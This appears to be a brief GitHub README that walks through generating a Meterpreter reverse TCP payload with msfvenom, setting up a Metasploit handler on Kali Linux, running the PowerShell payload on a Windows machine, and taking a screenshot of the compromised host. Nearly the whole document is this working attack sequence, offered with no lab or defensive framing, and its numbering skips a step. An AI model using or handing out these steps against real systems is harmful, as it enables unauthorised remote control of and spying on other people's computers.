# Metasploit-Meterpreter-Payload
How to set up meterpreter from Kali Linux to Windows
# Instructions
1. Insert ```msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={attack_machine_IP} LPORT=4444 -f psh-cmd``` to generate you payload.
2. Copy the payload ```powershell.exe...```
3. Insert ```msfconsole```
4. Insert ```use exploit/multi/handler```
5. Insert ```set payload windows/x64/meterpreter/reverse_tcp```
6. Insert ```set LHOST {attack_machine_IP}
7. insert ```exploit``` 
8. In Windows in Command Line insert your generated payload and return to handler
10. You must see this <img width="166" height="47" alt="image" src="https://github.com/user-attachments/assets/fc8c9fff-578d-47d3-a7c3-d03355780d79" />
11. Insert ```screenshot``` to take a screenshot of the attacked machine
